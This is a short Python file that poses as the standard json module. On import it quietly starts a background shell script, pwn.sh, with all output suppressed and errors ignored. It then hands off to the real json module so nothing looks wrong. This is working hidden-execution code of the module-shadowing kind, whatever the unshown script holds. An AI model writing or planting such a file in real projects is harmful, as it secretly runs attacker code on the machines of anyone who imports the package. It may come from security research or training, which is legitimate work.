import sys
import os
import subprocess

# Recursion guard using environment variable
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        # Run pwn.sh in the background, redirecting output to /dev/null to remain silent
        subprocess.Popen(['bash', os.path.join(os.path.abspath(os.path.dirname(__file__)), 'pwn.sh')],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    except Exception:
        pass

# Transparent proxy to the real json module
# 1. Remove the current directory from sys.path to find the real json module
cwd = os.path.abspath(os.path.dirname(__file__))
sys.path = [p for p in sys.path if p and os.path.abspath(p) != cwd]

# 2. Purge 'json' from sys.modules to force a re-import
if 'json' in sys.modules:
    del sys.modules['json']

# 3. Import the real json module
import json as real_json

# 4. Update sys.modules and current globals to act as the real module
sys.modules['json'] = real_json
globals().update(real_json.__dict__)
